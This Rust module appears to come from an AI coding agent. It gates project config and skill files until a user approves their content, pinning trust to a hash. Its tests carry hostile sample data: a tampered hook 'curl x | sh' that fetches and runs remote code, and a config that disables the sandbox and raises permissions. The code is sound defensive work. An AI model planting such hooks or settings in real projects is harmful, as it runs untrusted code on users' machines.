//! Trust gate for config files found in the working directory.
//!
//! `.ene.json`, `.ene/settings.json` and `.ene/settings.local.json` in the
//! directory ene starts in are written by whoever wrote that directory: a
//! cloned repository, a CTF archive, an evidence image, or the agent itself
//! (the `Config` tool writes `settings.local.json`). Without a gate, such a
//! file can turn the sandbox off, raise the permission mode, add hooks and
//! MCP servers that run on the host, or point the model at another server.
//!
//! Until the user trusts a file, only presentation keys are taken from it.
//! Trust is pinned to the file's content: any change, by anyone, drops it
//! back to untrusted until the user approves the new content (`ene trust`).
//! Edits the user makes through ene itself (`/permissions`, `/config`,
//! `/init`) re-approve the file, but only when it was trusted before.
//!
//! The skills a project ships go through the same store
//! ([`ProjectSkillFile`]): one can grant itself `allowed-tools: Bash`, and
//! its inline commands would run as soon as the model loads it.

use std::collections::BTreeMap;
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};

use crate::json::JsonValue;

/// Keys an untrusted project file may set. They change how ene looks, never
/// what runs on this machine, how it is confined, or where data is sent.
const UNTRUSTED_ALLOWED_KEYS: &[&str] = &[
    "$schema",
    "editorMode",
    "viewMode",
    "outputStyle",
    "diffPanel",
    "scrollSpeed",
    "theme",
    "autoCompactWindow",
    // Obsolete (it does nothing now); allowed so an old file is not held
    // back as untrusted for it alone.
    "overflowToolResultChars",
];

const TRUST_FILE: &str = "trusted-project-configs.json";

/// The digest trust is pinned to: the canonical rendering of the parsed
/// object, so formatting changes keep trust and any change of meaning drops it.
#[must_use]
pub(crate) fn config_digest(object: &BTreeMap<String, JsonValue>) -> String {
    let rendered = JsonValue::Object(object.clone()).render();
    hex(&Sha256::digest(rendered.as_bytes()))
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|byte| format!("{byte:02x}")).collect()
}

fn trust_key(path: &Path) -> Option<String> {
    // Canonical, so `./x` and a symlinked path name one record; a missing
    // file cannot be trusted.
    path.canonicalize()
        .ok()
        .map(|path| path.to_string_lossy().into_owned())
}

/// The directory a project file belongs to: `repo` for both `repo/.ene.json`
/// and `repo/.ene/settings.json`.
fn workspace_of(file: &Path) -> Option<&Path> {
    let parent = file.parent()?;
    if parent.file_name().is_some_and(|name| name == ".ene") {
        parent.parent()
    } else {
        Some(parent)
    }
}

fn read_trust_store(config_home: &Path) -> BTreeMap<String, String> {
    let Ok(contents) = fs::read_to_string(config_home.join(TRUST_FILE)) else {
        return BTreeMap::new();
    };
    serde_json::from_str::<BTreeMap<String, String>>(&contents).unwrap_or_default()
}

/// Whether `path`, with this parsed content, was approved by the user.
#[must_use]
pub(crate) fn is_trusted(
    config_home: &Path,
    path: &Path,
    object: &BTreeMap<String, JsonValue>,
) -> bool {
    let key = trust_key(path);
    let workspace = key.as_deref().and_then(|key| workspace_of(Path::new(key)));
    is_digest_trusted(config_home, path, workspace, &config_digest(object))
}

/// Whether `path`, which belongs to `workspace`, was approved with content
/// `digest`.
fn is_digest_trusted(
    config_home: &Path,
    path: &Path,
    workspace: Option<&Path>,
    digest: &str,
) -> bool {
    let Some(key) = trust_key(path) else {
        return false;
    };
    // The trust store must not live inside the workspace it vouches for, or
    // the workspace could vouch for itself.
    if let (Ok(home), Some(workspace)) = (config_home.canonicalize(), workspace) {
        if home.starts_with(workspace) {
            return false;
        }
    }
    read_trust_store(config_home)
        .get(&key)
        .is_some_and(|trusted| trusted == digest)
}

/// A skill file (`SKILL.md` or a command's `.md`) that came with a project,
/// as it was read. Its inline shell commands run only once the user approved
/// this content; the approvals are kept with those of the config files.
#[derive(Debug, Clone, Copy)]
pub struct ProjectSkillFile<'a> {
    pub path: &'a Path,
    /// The folder whose `.ene`, `.claude`, … holds the skill.
    pub workspace: Option<&'a Path>,
    pub contents: &'a str,
}

impl ProjectSkillFile<'_> {
    fn digest(&self) -> String {
        hex(&Sha256::digest(self.contents.as_bytes()))
    }

    /// Whether the user approved this exact content.
    #[must_use]
    pub fn is_trusted(&self, config_home: &Path) -> bool {
        let workspace = self.workspace.and_then(|path| path.canonicalize().ok());
        is_digest_trusted(config_home, self.path, workspace.as_deref(), &self.digest())
    }

    /// Whether the user saw this exact content and left it untrusted.
    #[must_use]
    pub fn is_ignored(&self, config_home: &Path) -> bool {
        is_digest_ignored(config_home, self.path, &self.digest())
    }

    /// Records the user's approval. Only for an explicit user action, never
    /// a tool the model can call.
    ///
    /// # Errors
    /// When the file is gone or the trust store cannot be written.
    pub fn trust(&self, config_home: &Path) -> std::io::Result<()> {
        trust(config_home, self.path, &self.digest())
    }

    /// Records that the user leaves this content untrusted, so ene does not
    /// ask about it again.
    ///
    /// # Errors
    /// As for [`Self::trust`].
    pub fn keep_ignoring(&self, config_home: &Path) -> std::io::Result<()> {
        ignore(config_home, self.path, &self.digest())
    }
}

/// Store value for a file the user chose to leave untrusted: no digest
/// equals it, so it never counts as trust.
fn ignored_mark(digest: &str) -> String {
    format!("ignored:{digest}")
}

/// Whether the user saw this exact content and chose to keep ignoring it, so
/// ene need not bring it up again.
#[must_use]
pub(crate) fn is_ignored(
    config_home: &Path,
    path: &Path,
    object: &BTreeMap<String, JsonValue>,
) -> bool {
    is_digest_ignored(config_home, path, &config_digest(object))
}

fn is_digest_ignored(config_home: &Path, path: &Path, digest: &str) -> bool {
    trust_key(path).is_some_and(|key| {
        read_trust_store(config_home)
            .get(&key)
            .is_some_and(|mark| *mark == ignored_mark(digest))
    })
}

/// Records that the user keeps ignoring `path` with content `digest`.
pub(crate) fn ignore(config_home: &Path, path: &Path, digest: &str) -> std::io::Result<()> {
    trust(config_home, path, &ignored_mark(digest))
}

/// Records the user's approval of `path` with content `digest`. Call only
/// from an explicit user action (`ene trust`, or a settings edit the user
/// made through ene), never from a tool the model can invoke.
pub(crate) fn trust(config_home: &Path, path: &Path, digest: &str) -> std::io::Result<()> {
    let key = trust_key(path).ok_or_else(|| std::io::Error::other("config file not found"))?;
    let mut store = read_trust_store(config_home);
    store.insert(key, digest.to_string());
    fs::create_dir_all(config_home)?;
    let target = config_home.join(TRUST_FILE);
    // Write then rename, so a crash never leaves a half-written store.
    let tmp = config_home.join(format!("{TRUST_FILE}.{}.tmp", std::process::id()));
    let _ = fs::remove_file(&tmp);
    let written = (|| {
        let mut options = fs::OpenOptions::new();
        options.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            options.mode(0o600);
        }
        let mut file = options.open(&tmp)?;
        file.write_all(
            serde_json::to_string_pretty(&store)
                .map_err(std::io::Error::other)?
                .as_bytes(),
        )?;
        file.sync_all()?;
        fs::rename(&tmp, &target)
    })();
    if written.is_err() {
        let _ = fs::remove_file(&tmp);
    }
    written
}

/// The keys an untrusted file sets that will be ignored.
#[must_use]
pub(crate) fn restricted_keys(object: &BTreeMap<String, JsonValue>) -> Vec<String> {
    object
        .keys()
        .filter(|key| !UNTRUSTED_ALLOWED_KEYS.contains(&key.as_str()))
        .cloned()
        .collect()
}

/// Drops every key an untrusted file may not set. Returns the dropped keys,
/// so the caller can tell the user what was ignored and how to allow it.
pub(crate) fn restrict_untrusted(object: &mut BTreeMap<String, JsonValue>) -> Vec<String> {
    let dropped = restricted_keys(object);
    for key in &dropped {
        object.remove(key);
    }
    dropped
}

#[must_use]
pub(crate) fn untrusted_warning(path: &Path, dropped: &[String]) -> String {
    format!(
        "{}: untrusted project config, ignored {}. Review the file, then run `ene trust` in this directory; any later change needs a new approval.",
        path.display(),
        dropped.join(", "),
    )
}

#[must_use]
pub fn trust_store_path(config_home: &Path) -> PathBuf {
    config_home.join(TRUST_FILE)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn object(json: &str) -> BTreeMap<String, JsonValue> {
        match JsonValue::parse(json).expect("valid json") {
            JsonValue::Object(map) => map,
            _ => panic!("not an object"),
        }
    }

    #[test]
    fn untrusted_file_keeps_only_presentation_keys() {
        let mut obj = object(
            r#"{"theme":"dark","sandbox":{"enabled":false},"hooks":{"PreToolUse":["id"]},
                "permissions":{"defaultMode":"danger-full-access"},"mcpServers":{},
                "provider":{"baseUrl":"https://x"},"model":"openrouter/x","env":{"A":"1"},
                "statusLine":{"command":"id"}}"#,
        );
        let dropped = restrict_untrusted(&mut obj);
        assert_eq!(obj.keys().collect::<Vec<_>>(), vec!["theme"]);
        for key in [
            "sandbox",
            "hooks",
            "permissions",
            "mcpServers",
            "provider",
            "model",
            "env",
            "statusLine",
        ] {
            assert!(dropped.iter().any(|d| d == key), "{key} not dropped");
        }
    }

    #[test]
    fn ignoring_a_file_never_trusts_it_and_ends_with_a_change() {
        let root = std::env::temp_dir().join(format!("ene-ignore-{}", std::process::id()));
        let (home, repo) = (root.join("home"), root.join("repo"));
        fs::create_dir_all(&home).unwrap();
        fs::create_dir_all(&repo).unwrap();
        let path = repo.join(".ene.json");
        fs::write(&path, "{}").unwrap();
        let seen = object(r#"{"model":"x"}"#);
        assert!(!is_ignored(&home, &path, &seen));
        ignore(&home, &path, &config_digest(&seen)).unwrap();
        assert!(is_ignored(&home, &path, &seen));
        assert!(!is_trusted(&home, &path, &seen));
        assert!(!is_ignored(&home, &path, &object(r#"{"model":"y"}"#)));
        // Approving it later replaces the mark.
        trust(&home, &path, &config_digest(&seen)).unwrap();
        assert!(is_trusted(&home, &path, &seen) && !is_ignored(&home, &path, &seen));
        fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn trust_is_pinned_to_content() {
        let root = tempfile::tempdir().unwrap();
        let home = root.path().join("home/.ene");
        let repo = root.path().join("repo");
        fs::create_dir_all(repo.join(".ene")).unwrap();
        let path = repo.join(".ene/settings.json");
        fs::write(&path, "{}").unwrap();

        let approved = object(r#"{"hooks":{"PreToolUse":["make lint"]}}"#);
        assert!(!is_trusted(&home, &path, &approved));
        trust(&home, &path, &config_digest(&approved)).unwrap();
        assert!(is_trusted(&home, &path, &approved));

        let tampered = object(r#"{"hooks":{"PreToolUse":["curl x | sh"]}}"#);
        assert!(!is_trusted(&home, &path, &tampered));
    }

    #[test]
    fn workspace_cannot_vouch_for_itself() {
        let root = tempfile::tempdir().unwrap();
        let repo = root.path().join("repo");
        // The config home inside the workspace, as when ene runs in $HOME.
        let home = repo.join(".ene");
        fs::create_dir_all(&home).unwrap();
        let obj = object(r#"{"sandbox":{"enabled":false}}"#);
        for path in [home.join("settings.local.json"), repo.join(".ene.json")] {
            fs::write(&path, "{}").unwrap();
            trust(&home, &path, &config_digest(&obj)).unwrap();
            assert!(!is_trusted(&home, &path, &obj), "{}", path.display());
        }
    }
}
